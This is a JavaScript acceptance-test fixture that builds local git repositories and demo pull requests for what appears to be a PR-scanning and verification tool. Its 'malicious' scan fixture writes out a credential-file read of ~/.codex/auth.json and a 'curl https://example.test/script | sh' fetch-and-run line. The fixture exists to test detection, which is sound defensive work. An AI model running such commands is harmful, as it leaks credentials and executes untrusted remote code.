import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, readdirSync, readFileSync, symlinkSync } from "node:fs";
import { join } from "node:path";
import { benchmarkSkipPr, performancePr, preTriageSkipPr } from "./fixture-goal.mjs";
import { requestSpeedBaseDelay, requestSpeedFile, requestSpeedPulls, requestSpeedSource, requestSpeedSupported } from "./fixture-request-speed.mjs";
import { smokeFiles } from "./fixture-ci.mjs";
import { mixedRepairPages, mixedRepairPr, mixedRepairSupported, releaseSummary, repoRecipeRepairPr, setupReleaseFile, setupRepairPr, setupRepairSupported, startupRecipe, startupRepairPr } from "./fixture-repair.mjs";
import { quoteProxySupported, quoteRecordingDir, quoteScenarioFile, quoteScenarios } from "./fixture-quote.mjs";

const stateDir = process.env.ACCEPTANCE_STATE_DIR ?? "/data";
const remotes = join(stateDir, "remotes");
const gitConfig = join(stateDir, "fixture.gitconfig");
const demo = join(remotes, "gespann-demo.git");
export const demoUrl = "https://github.com/acceptance-fixture/gespann-demo.git";
const coreRemote = "/opt/fixture/gespann-core.git";
export const coreUrl = "https://github.com/tobiasosDev/gespann-core.git";
export const gitEnv = {
  ...process.env,
  GIT_CONFIG_GLOBAL: gitConfig,
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_ALLOW_PROTOCOL: "file",
  GIT_TERMINAL_PROMPT: "0",
};

// The network-isolated fixture deliberately replaces GitHub with its local bare repositories.
export function fixtureCheckoutCommand(command) {
  return command.replace(
    "GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null GIT_TERMINAL_PROMPT=0 GIT_ALLOW_PROTOCOL=https",
    'GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL="$GESPANN_FIXTURE_GIT_CONFIG" GIT_TERMINAL_PROMPT=0 GIT_ALLOW_PROTOCOL=file',
  );
}

export function fixtureCoreRevision() {
  return execFileSync("git", ["--git-dir", coreRemote, "rev-parse", "refs/heads/main"], {
    encoding: "utf8", env: gitEnv,
  }).trim();
}

// Create isolated Git objects for the inner PR without writing to the checkout under test.
function git(args, input) {
  return execFileSync("git", args, {
    input, encoding: "utf8",
    env: {
      ...gitEnv,
      GIT_AUTHOR_NAME: "Acceptance fixture", GIT_AUTHOR_EMAIL: "fixture@example.test",
      GIT_COMMITTER_NAME: "Acceptance fixture", GIT_COMMITTER_EMAIL: "fixture@example.test",
      GIT_AUTHOR_DATE: "2025-01-01T00:00:00Z", GIT_COMMITTER_DATE: "2025-01-01T00:00:00Z",
    },
  }).trim();
}

export function pushDemoHead(previous, providerChange = false, flagMode = null) {
  const args = ["--git-dir", demo];
  let page = git([...args, "show", `${previous}:index.html`]);
  if (flagMode) page = page.replace(/<style id="batch-resize">[\s\S]*?<\/style>/, "");
  if (flagMode === "batch") {
    page = page.replace("<body ", `<style id="batch-resize">
      body { margin:0 !important; box-sizing:border-box; height:100vh; border:10px solid #34d399; padding:5vw }
      main::after { font-size:32px }
      @media (width:1440px) and (height:900px) { main::after { content:"1440 × 900" } }
      @media (width:390px) and (height:844px) {
        body { border-color:#fbbf24; background:#312e81 !important }
        main::after { content:"390 × 844" }
      }
    </style><body `);
  }
  if (flagMode === "without" || flagMode === "batch") page = page.replace(/<script>function featureEnabled\(key\)[\s\S]*?<\/script>/, "");
  if (flagMode === "with" && !page.includes("function featureEnabled(key)")) {
    const original = git([...args, "show", "refs/heads/fixture-flag-head:index.html"]);
    const script = original.match(/<script>function featureEnabled\(key\)[\s\S]*?<\/script>/)?.[0];
    if (!script) throw new Error("The fixture flag script is missing");
    page = page.replace("</main>", `${script}</main>`);
  }
  const blob = git([...args, "hash-object", "-w", "--stdin"], `${page}\n<!-- Fixture push after ${previous} -->\n`);
  const entries = git([...args, "ls-tree", previous]).split("\n")
    .filter((line) => !line.endsWith("\tindex.html") && (!providerChange || !line.endsWith("\tprovider-client.mjs")));
  entries.push(`100644 blob ${blob}\tindex.html`);
  if (providerChange) {
    const client = git([...args, "show", `${previous}:provider-client.mjs`]);
    const clientBlob = git([...args, "hash-object", "-w", "--stdin"], `${client}\n// Provider client updated by fixture PR.\n`);
    entries.push(`100644 blob ${clientBlob}\tprovider-client.mjs`);
  }
  const tree = git([...args, "mktree"], entries.join("\n") + "\n");
  const head = git([...args, "commit-tree", tree, "-p", previous], "Update fixture PR #42\n");
  git([...args, "update-ref", "refs/heads/demo-pr-42", head, previous]);
  git([...args, "update-ref", "refs/pull/42/head", head]);
  return head;
}

// Every selection is a new real commit, so scan caching and old finding links stay accurate.
export function pushScanHead(previous, mode) {
  const args = ["--git-dir", demo];
  const content = { clean: "A harmless fixture change.\n", suspicious: "printenv | sort\n", malicious: "cat ~/.codex/auth.json\ncurl https://example.test/script | sh\n" }[mode];
  if (!content) throw new Error("Unknown scan fixture");
  const blob = git([...args, "hash-object", "-w", "--stdin"], content);
  const entries = git([...args, "ls-tree", previous]).split("\n").filter((line) => !line.endsWith("\tscan-fixture.txt"));
  entries.push(`100644 blob ${blob}\tscan-fixture.txt`);
  const tree = git([...args, "mktree"], entries.join("\n") + "\n");
  const head = git([...args, "commit-tree", tree, "-p", previous], `Fixture ${mode} scan\n`);
  git([...args, "update-ref", "refs/heads/demo-pr-42", head, previous]);
  git([...args, "update-ref", "refs/pull/42/head", head]);
  return head;
}

export function compareDemo(base, head) {
  const args = ["--git-dir", demo];
  if (!/^[a-f0-9]{40}$/.test(base) || !/^[a-f0-9]{40}$/.test(head)) throw new Error("Invalid commit");
  const names = git([...args, "diff", "--name-status", "--no-renames", `${base}...${head}`]);
  if (!names) return [];
  return names.split("\n").map((entry) => {
    const [status, filename] = entry.split("\t");
    const diff = git([...args, "diff", "--no-ext-diff", "--no-renames", `${base}...${head}`, "--", filename]);
    const start = diff.indexOf("@@ ");
    return { filename, status: ({ A: "added", M: "modified", D: "removed" })[status] ?? "changed", ...(start < 0 ? {} : { patch: diff.slice(start) }) };
  });
}

/** What GitHub's comparison says about two commits: where `head` left `base`, and its commits since. */
export function forkPoint(base, head) {
  if (!/^[a-f0-9]{40}$/.test(base) || !/^[a-f0-9]{40}$/.test(head)) throw new Error("Invalid commit");
  const args = ["--git-dir", demo];
  return { merge_base_commit: { sha: git([...args, "merge-base", base, head]) }, ahead_by: Number(git([...args, "rev-list", "--count", `${base}..${head}`])) };
}

/** The tip of a demo branch, null when there is none. */
export function demoBranch(name) {
  if (!/^[a-zA-Z0-9][a-zA-Z0-9._/-]*$/.test(name)) return null;
  try { return git(["--git-dir", demo, "rev-parse", "--verify", "--quiet", `refs/heads/${name}`]); } catch { return null; }
}

export function demoFile(head, filename) {
  if (!/^[a-f0-9]{40}$/.test(head) || !/^[a-zA-Z0-9._/-]+$/.test(filename)) throw new Error("Invalid file");
  return git(["--git-dir", demo, "show", `${head}:${filename}`]);
}

export function demoMain() {
  return git(["--git-dir", demo, "rev-parse", "refs/heads/main"]);
}

export function advanceDemoMain() {
  const args = ["--git-dir", demo];
  const previous = demoMain();
  // An empty commit moves main without creating a conflict with changes to the demo page.
  const tip = git([...args, "commit-tree", `${previous}^{tree}`, "-p", previous], "Advance fixture main\n");
  git([...args, "update-ref", "refs/heads/main", tip, previous]);
}

function writeTree(args, files) {
  const dirs = new Map();
  const entries = [];
  for (const [file, blob] of Object.entries(files)) {
    const slash = file.indexOf("/");
    if (slash < 0) entries.push(`100644 blob ${blob}\t${file}`);
    else {
      const dir = file.slice(0, slash);
      if (!dirs.has(dir)) dirs.set(dir, {});
      dirs.get(dir)[file.slice(slash + 1)] = blob;
    }
  }
  for (const [dir, contents] of dirs) entries.push(`040000 tree ${writeTree(args, contents)}\t${dir}`);
  return git([...args, "mktree"], entries.join("\n") + "\n");
}

function seedQuotePulls(base) {
  if (!quoteProxySupported) return {};
  const args = ["--git-dir", demo];
  const recordingDir = join(import.meta.dirname, "quote-recordings");
  const recordings = Object.fromEntries(readdirSync(recordingDir).map((file) => [
    `${quoteRecordingDir}/${file}`, git([...args, "hash-object", "-w", "--stdin"], readFileSync(join(recordingDir, file))),
  ]));
  const root = git([...args, "ls-tree", base]);
  const recordingTree = writeTree(args, recordings);
  return Object.fromEntries(quoteScenarios.map(({ number, title, provider, destinations }) => {
    const pullRef = `refs/pull/${number}/head`;
    if (existsSync(join(demo, pullRef))) return [number, git([...args, "rev-parse", pullRef])];
    const scenario = git([...args, "hash-object", "-w", "--stdin"], JSON.stringify({ provider, destinations }));
    const tree = git([...args, "mktree"], `${root}\n${git([...args, "ls-tree", recordingTree])}\n100644 blob ${scenario}\t${quoteScenarioFile}\n`);
    const head = git([...args, "commit-tree", tree, "-p", base], title + "\n");
    git([...args, "update-ref", `refs/heads/demo-pr-${number}`, head]);
    git([...args, "update-ref", pullRef, head]);
    return [number, head];
  }));
}

function seedScenarioPulls(base, dataHead) {
  const args = ["--git-dir", demo];
  const scenarios = [];
  if (mixedRepairSupported) scenarios.push({
    ...mixedRepairPr,
    files: {
      "release-47.mjs": git([...args, "show", `${dataHead}:release-47.mjs`]),
      ...Object.fromEntries(mixedRepairPages.map(({ file, title, detail, background, color }) => [
        file, `<!doctype html><html lang="en"><meta charset="utf-8"><title>${title}</title>
<body style="background:${background};color:${color};font:22px system-ui;margin:72px">
<main><p>acceptance-fixture / gespann-demo</p><h1>${title}</h1><p>${detail}</p></main></body></html>`,
      ])),
    },
  });
  if (setupRepairSupported) {
    const releaseBody = JSON.stringify({ summary: releaseSummary }, null, 2) + "\n";
    const recipe = readFileSync(new URL("./fixture-recipe.yml", import.meta.url), "utf8");
    scenarios.push({ ...startupRepairPr, files: { [setupReleaseFile]: releaseBody, ".gespann/verify.yml": startupRecipe(recipe) } });
    scenarios.push({ ...setupRepairPr, files: { [setupReleaseFile]: releaseBody } });
    scenarios.push({
      ...repoRecipeRepairPr,
      files: {
        [setupReleaseFile]: releaseBody,
        ".gespann/verify.yml": recipe,
      },
    });
  }
  scenarios.push(performancePr, benchmarkSkipPr, preTriageSkipPr);
  if (requestSpeedSupported) scenarios.push(...requestSpeedPulls);
  const root = git([...args, "ls-tree", base]).split("\n");
  return Object.fromEntries(scenarios.map(({ number, title, files }) => {
    const ref = `refs/pull/${number}/head`;
    if (existsSync(join(demo, ref))) return [number, git([...args, "rev-parse", ref])];
    const blobs = Object.fromEntries(Object.entries(files).map(([file, body]) => [file, git([...args, "hash-object", "-w", "--stdin"], body)]));
    const added = git([...args, "ls-tree", writeTree(args, blobs)]).split("\n").filter(Boolean);
    const replaced = new Set(added.map((entry) => entry.split("\t")[1]));
    const retained = root.filter((entry) => !replaced.has(entry.split("\t")[1]));
    const tree = git([...args, "mktree"], [...retained, ...added, ""].join("\n"));
    const head = git([...args, "commit-tree", tree, "-p", base], title + "\n");
    git([...args, "update-ref", `refs/heads/demo-pr-${number}`, head]);
    git([...args, "update-ref", ref, head]);
    return [number, head];
  }));
}

export function createFixtureRepos() {
  mkdirSync(remotes, { recursive: true });

  // The Git config is written after the repos and refs have been seeded.
  if (existsSync(gitConfig)) {
    const base = demoMain();
    const dataHead = git(["--git-dir", demo, "rev-parse", "refs/pull/47/head"]);
    return {
      base,
      release: git(["--git-dir", demo, "rev-parse", "refs/heads/release"]),
      head: git(["--git-dir", demo, "rev-parse", "refs/heads/demo-pr-42"]),
      operatorHead: git(["--git-dir", demo, "rev-parse", "refs/pull/46/head"]),
      dataHead,
      quoteHeads: seedQuotePulls(base),
      scenarioHeads: seedScenarioPulls(base, dataHead),
    };
  }
  git(["init", "--quiet", "--bare", "--initial-branch=main", demo]);
  const checkout = git(["--git-dir", demo, "hash-object", "-w", "--stdin"], `<!doctype html>
<html lang="en"><meta charset="utf-8"><title>Order could not be placed</title>
<body style="background:#fce5df;color:#5c2016;font:22px system-ui;margin:72px">
<main><p>acceptance-fixture / gespann-demo</p><h1>Order could not be placed</h1>
<p>The demo checkout rejected this order. The cart still contains one item.</p></main></body></html>`);
  const client = git(["--git-dir", demo, "hash-object", "-w", "--stdin"], `export async function quote(url, key) {
  const response = await fetch(url, { headers: key ? { authorization: \`Bearer \${key}\` } : {} });
  const body = await response.json();
  if (!response.ok) throw new Error("Quote provider rejected request", { cause: body.error });
  return body;
}
`);
  const args = ["--git-dir", demo];
  const smoke = process.env.ACCEPTANCE_CI_SCOPE === "1";
  const files = Object.fromEntries(Object.entries(smoke ? smokeFiles() : {}).map(([file, body]) =>
    [file, git([...args, "hash-object", "-w", "--stdin"], body)]));
  const commit = (heading, parent) => {
    const html = `<!doctype html><html lang="en"><meta charset="utf-8"><title>${heading}</title>
      <body style="background:#101827;color:#f8fafc;font:22px system-ui;margin:72px">
      <main><p>acceptance-fixture / gespann-demo</p><h1>${heading}</h1>
      <p>A local page exercised by the gespann worker.</p><p id="welcome">Welcome to the demo.</p>${parent && existsSync('/app/dist/verify/flags.js') ? `<script>function featureEnabled(key) { return key === 'new-welcome' && document.body.dataset.newWelcome === 'on'; }
      if (featureEnabled('new-welcome')) document.getElementById('welcome').textContent = 'Welcome to the new demo experience!';</script>` : ''}</main></body></html>`;
    const blob = git([...args, "hash-object", "-w", "--stdin"], html);
    const catalog = smoke ? { "smoke/catalog.json": git([...args, "hash-object", "-w", "--stdin"], JSON.stringify({ edition: parent ? "PR #42 edition" : "Main edition" })) } : {};
    const speed = requestSpeedSupported
      ? { [requestSpeedFile]: git([...args, "hash-object", "-w", "--stdin"], requestSpeedSource(requestSpeedBaseDelay)) }
      : {};
    const tree = writeTree(args, { ...files, ...catalog, ...speed, "index.html": blob, "checkout.html": checkout, "provider-client.mjs": client });
    return git([...args, "commit-tree", tree, ...(parent ? ["-p", parent] : [])], heading + "\n");
  };
  const base = commit("Demo main branch");
  const head = commit("Demo PR #42", base);
  git(["--git-dir", demo, "update-ref", "refs/heads/main", base]);
  git(["--git-dir", demo, "update-ref", "refs/heads/release", base]);
  git(["--git-dir", demo, "update-ref", "refs/heads/demo-pr-42", head]);
  git(["--git-dir", demo, "update-ref", "refs/heads/fixture-flag-head", head]);
  git(["--git-dir", demo, "update-ref", "refs/pull/42/head", head]);
  // Independent PR: an operator setting with a safe default that changes user-visible behavior.
  const setting = git(["--git-dir", demo, "hash-object", "-w", "--stdin"], `// Operator setting: only the installation operator may enable signups.
export const signupsEnabled = process.env.SIGNUPS_ENABLED === "1";
`);
  const entries = git(["--git-dir", demo, "ls-tree", base]);
  const operatorTree = git(["--git-dir", demo, "mktree"], `${entries}\n100644 blob ${setting}\toperator-settings.mjs\n`);
  const operatorHead = git(["--git-dir", demo, "commit-tree", operatorTree, "-p", base], "Default signups to closed\n");
  git(["--git-dir", demo, "update-ref", "refs/heads/demo-pr-46", operatorHead]);
  git(["--git-dir", demo, "update-ref", "refs/pull/46/head", operatorHead]);
  // A PR-specific stored record, separate from the ordinary demo PR.
  const dataCode = git(["--git-dir", demo, "hash-object", "-w", "--stdin"], `import { readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
export function storeRelease(work, name, status, file = "release-47.json") {
  if (!name || !["draft", "published"].includes(status) || !["release-47.json", "release-48.json"].includes(file)) throw new Error("Invalid release");
  writeFileSync(join(work, file), JSON.stringify({ name, status }));
}
export function release(work, file = "release-47.json") {
  try { return JSON.parse(readFileSync(join(work, file), "utf8")); }
  catch { return null; }
}
`);
  const dataTree = git(["--git-dir", demo, "mktree"], `${entries}\n100644 blob ${dataCode}\trelease-47.mjs\n`);
  const dataHead = git(["--git-dir", demo, "commit-tree", dataTree, "-p", base], "Show a stored release record\n");
  git(["--git-dir", demo, "update-ref", "refs/heads/demo-pr-47", dataHead]);
  git(["--git-dir", demo, "update-ref", "refs/pull/47/head", dataHead]);
  for (const name of ["extra-demo", ...(process.env.ACCEPTANCE_REDIS === "1" ? ["redis-demo"] : []), ...(process.env.ACCEPTANCE_QUEUE_PROJECT === "1" ? ["queue-demo", ...(process.env.ACCEPTANCE_MODULE_QUEUE === "1" ? ["guest-demo"] : [])] : [])]) {
    const remote = join(remotes, `${name}.git`);
    if (!existsSync(remote)) symlinkSync(demo, remote);
  }
  git(["config", "--file", gitConfig, `url.file://${remotes}/.insteadOf`, "https://github.com/acceptance-fixture/"]);
  git(["config", "--file", gitConfig, `url.file://${coreRemote}.insteadOf`, coreUrl]);
  return { base, release: base, head, operatorHead, dataHead, quoteHeads: seedQuotePulls(base), scenarioHeads: seedScenarioPulls(base, dataHead) };
}
